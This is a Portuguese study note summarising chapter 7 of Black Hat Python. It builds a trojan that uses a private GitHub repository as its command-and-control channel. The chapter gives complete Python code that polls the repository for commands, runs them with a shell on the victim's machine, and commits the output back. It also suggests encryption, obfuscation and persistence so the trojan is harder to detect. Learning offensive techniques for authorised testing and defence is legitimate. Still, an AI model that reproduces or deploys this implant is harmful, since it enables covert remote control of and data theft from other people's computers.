---
tipo: referência
notion_id: 1c3b843c69aa8109be4cfd81da6d516f
fonte_url: https://app.notion.com/p/1c3b843c69aa8109be4cfd81da6d516f
titulo_original: Capítulo 7 - Criando um Trojan Controlado pelo GitHub
caminho_original:
- GDS Defence
- Conteúdo
- 'Biblioteca '
- Biblioteca
- Black Hat Python
- Capítulos
tags_originais: []
ultima_edicao_origem: '2025-03-27T17:46:52.323Z'
tags:
- area/programacao-e-automacao
- tipo/referencia
- origem/gds-defence
- estudo/capitulo
- tema/linguagens-e-algoritmos
- tecnologia/python
estado_importacao: completa
fonte_exportacao: 99 - Anexos/GDS Defence/Conteúdo/Biblioteca/Biblioteca/Black Hat Python/Capítulos/Capítulo 7 - Criando um Trojan Controlado pelo Git 1c3b843c69aa8109be4cfd81da6d516f.md
cobertura_conteudo: a_revisar
responsavel: gds_area_04
revisao_tecnica: pendente
estado_pendencia: em_revisao
pendencias:
- Cotejar fonte e escopo e revisar as salvaguardas de laboratório isolado e autorização antes de usar o capítulo como instrução.
areas_de_origem:
- 21 - Análise de malware e engenharia reversa
papel_estudo: capitulo
obra: Black Hat Python
capitulo: 7
areas_relacionadas:
- area/analise-de-malware-e-engenharia-reversa
ordem_leitura: 14
---
# 07 - Criando um Trojan Controlado pelo GitHub

[[04 - Programação e automação/Livros/Black Hat Python/00 - Índice - Black Hat Python|Black Hat Python]]  ·  [[04 - Programação e automação/Livros/Black Hat Python/06 - Extensões para o Burp Suite|← Anterior]]  ·  [[04 - Programação e automação/Livros/Black Hat Python/08 - Criando um Backdoor para Windows|Próximo →]]

Capítulo: 7
Tópico: Malware

# **Capítulo 7: Criando um Trojan Controlado pelo GitHub**

Trojan é um tipo de malware que permite ao atacante assumir o controle de uma máquina comprometida. Neste capítulo, vamos construir um trojan que utiliza o GitHub como seu canal de comando e controle (C2). O GitHub será usado para enviar comandos ao trojan e receber a saída desses comandos de volta, mascarando a comunicação maliciosa dentro de uma plataforma legítima.

## **Objetivos deste capítulo:**

- Usar o GitHub como um canal de comunicação C2.
- Construir um trojan básico que se conecta ao GitHub.
- Enviar comandos remotamente e receber respostas.

## **Visão Geral da Arquitetura**

A ideia central é utilizar o GitHub como um mecanismo para troca de informações entre o trojan e o atacante. O trojan será executado na máquina da vítima e irá:

1. Consultar periodicamente o repositório no GitHub em busca de novos comandos.
2. Executar os comandos recebidos.
3. Enviar de volta a saída dos comandos para o repositório.

Essa arquitetura é difícil de detectar, pois todo o tráfego está encapsulado em comunicações legítimas com a API do GitHub.

## **Criando o Repositório no GitHub**

O primeiro passo é criar um repositório privado no GitHub, que servirá como a central de comando e controle. Vamos assumir que o repositório foi criado e que temos acesso a um *token* de autenticação pessoal para acessar a API do GitHub. Esse *token* permite que o trojan faça *commits* e leia conteúdo do repositório.

**Passos:**

1. Crie um repositório privado no GitHub.
2. Gere um *token* de acesso pessoal no GitHub com permissões para leitura e gravação no repositório.

## **Dependências do Python**

Vamos usar a biblioteca `github3.py` para interagir com a API do GitHub. Instale a biblioteca usando:

```bash
pip install github3.py
```

## **Estrutura do Código do Trojan**

O código do trojan será dividido em três partes principais:

1. **Autenticação no GitHub**: Estabelecendo uma conexão segura com a API.
2. **Checagem de Novos Comandos**: Verificando se novos comandos foram enviados pelo atacante.
3. **Execução e Resposta**: Executando os comandos e enviando a saída de volta ao repositório.

## **Autenticando no GitHub**

A primeira parte do código será responsável por se autenticar no GitHub usando o *token* de acesso. Vamos criar uma função chamada `connect_to_github()` para isso:

```python
import github3

def connect_to_github():
    # Substitua 'meu-token' pelo token de autenticação gerado no GitHub
    gh = github3.login(token="meu-token")
    repo = gh.repository("seu-usuario", "nome-do-repositorio")
    return repo
```

Aqui, estamos usando o método `github3.login()` para autenticar no GitHub usando um *token* de acesso. A função retorna um objeto de repositório para interagir com o repositório no GitHub.

## **Checando Novos Comandos no Repositório**

Agora que temos uma conexão com o repositório, a próxima etapa é checar se há novos comandos disponíveis. Para isso, vamos ler o conteúdo de um arquivo específico no repositório que armazenará os comandos:

```python
import base64

def get_file_contents(repo, filepath):
    # Obtém o conteúdo do arquivo de comandos no repositório
    branch = repo.branch("main")
    tree = branch.commit.commit.tree.recurse()

    for filename in tree.tree:
        if filename.path == filepath:
            file_contents = repo.file_contents(filepath)
            return base64.b64decode(file_contents.content)

    return None
```

Nesta função, usamos `repo.file_contents()` para acessar um arquivo específico no repositório, e depois decodificamos o conteúdo base64 do arquivo. Este arquivo será o lugar onde o atacante colocará os comandos que o trojan irá executar.

## **Executando os Comandos e Enviando Resultados**

Após baixar os comandos, o trojan deve executar o comando e enviar de volta a saída ao repositório. Usaremos a função `subprocess` para executar os comandos no sistema operacional e obter a saída:

```python
import subprocess

def execute_command(command):
    # Executa o comando recebido e retorna a saída
    command_output = subprocess.check_output(command, shell=True)
    return command_output
```

A função `subprocess.check_output()` executa o comando no sistema da vítima e retorna a saída. Essa saída será enviada de volta ao repositório como um arquivo de resultado.

## **Enviando a Resposta para o GitHub**

Finalmente, após executar o comando, o trojan precisa enviar a saída de volta ao GitHub. Podemos fazer isso criando um novo arquivo no repositório com a resposta:

```python
def post_results(repo, filepath, data):
    # Codifica a saída do comando em base64 e faz commit no repositório
    repo.create_file(filepath, "Adicionando resultados", base64.b64encode(data))
```

Aqui usamos `repo.create_file()` para criar um novo arquivo no repositório e armazenar os resultados da execução. O conteúdo dos resultados é codificado em base64 antes de ser enviado.

## **Código Completo do Trojan**

Agora vamos juntar todas as partes para construir o código completo do trojan:

```python
import github3
import subprocess
import base64
import time

def connect_to_github():
    gh = github3.login(token="meu-token")
    repo = gh.repository("seu-usuario", "nome-do-repositorio")
    return repo

def get_file_contents(repo, filepath):
    branch = repo.branch("main")
    tree = branch.commit.commit.tree.recurse()

    for filename in tree.tree:
        if filename.path == filepath:
            file_contents = repo.file_contents(filepath)
            return base64.b64decode(file_contents.content)

    return None

def execute_command(command):
    command_output = subprocess.check_output(command, shell=True)
    return command_output

def post_results(repo, filepath, data):
    repo.create_file(filepath, "Adicionando resultados", base64.b64encode(data))

def main():
    repo = connect_to_github()

    while True:
        command = get_file_contents(repo, "comandos.txt")

        if command:
            result = execute_command(command)
            post_results(repo, "resultado.txt", result)

        time.sleep(60)

if __name__ == "__main__":
    main()
```

## **Funcionamento do Trojan**

1. **Conexão com o GitHub**: O trojan se conecta ao repositório GitHub usando um token de autenticação.
2. **Checagem de Comandos**: A cada 60 segundos, o trojan verifica se há novos comandos no arquivo `comandos.txt` no repositório.
3. **Execução do Comando**: Se um comando for encontrado, o trojan o executa no sistema da vítima.
4. **Postagem dos Resultados**: O resultado da execução é codificado em base64 e enviado de volta ao repositório como `resultado.txt`.

## **Melhorias Potenciais**

- **Criptografia**: Embora o trojan utilize base64, que é uma codificação simples, seria interessante adicionar criptografia real para proteger a comunicação entre o trojan e o repositório.
- **Ofuscação do Código**: Para evitar que o trojan seja facilmente detectado, técnicas de ofuscação podem ser usadas para esconder suas funcionalidades.
- **Persistência**: Adicionar técnicas de persistência permitiria que o trojan fosse reiniciado após a reinicialização do sistema da vítima.

### **Conclusão**

Neste capítulo, construímos um trojan básico controlado pelo GitHub, utilizando a API do GitHub para enviar comandos e receber resultados de volta. Embora este exemplo seja simples, ele mostra como as plataformas legítimas podem ser usadas para mascarar atividades maliciosas. No entanto, em um ambiente de testes de penetração ética, essas técnicas podem ser usadas para explorar vulnerabilidades e aumentar a segurança de sistemas.

Nos próximos capítulos, continuaremos a explorar técnicas avançadas de desenvolvimento de ferramentas para testes de penetração e segurança ofensiva.
